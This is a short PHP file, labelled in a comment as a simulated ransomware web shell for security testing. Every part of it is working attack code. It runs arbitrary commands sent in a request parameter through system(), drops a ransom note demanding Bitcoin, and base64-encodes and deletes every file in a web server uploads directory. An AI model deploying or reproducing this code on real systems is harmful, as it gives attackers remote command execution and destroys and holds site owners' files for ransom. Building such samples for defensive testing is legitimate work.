<?php
// Simulated ransomware-like PHP web shell for security testing purposes
if(isset($_REQUEST['cmd'])) {
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}

// File encryption simulation
function encryptFiles($directory) {
    $files = glob($directory . '/*');
    foreach ($files as $file) {
        if (is_file($file)) {
            $content = file_get_contents($file);
            $encrypted = base64_encode($content);
            file_put_contents($file . '.locked', $encrypted);
            unlink($file);
        }
    }
}

// Ransom note
$ransom_note = "Your files have been encrypted. Send 1 BTC to wallet address 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa to receive the decryption key.";
file_put_contents("README_DECRYPT.txt", $ransom_note);

// Execute
encryptFiles("/var/www/html/uploads");
?>

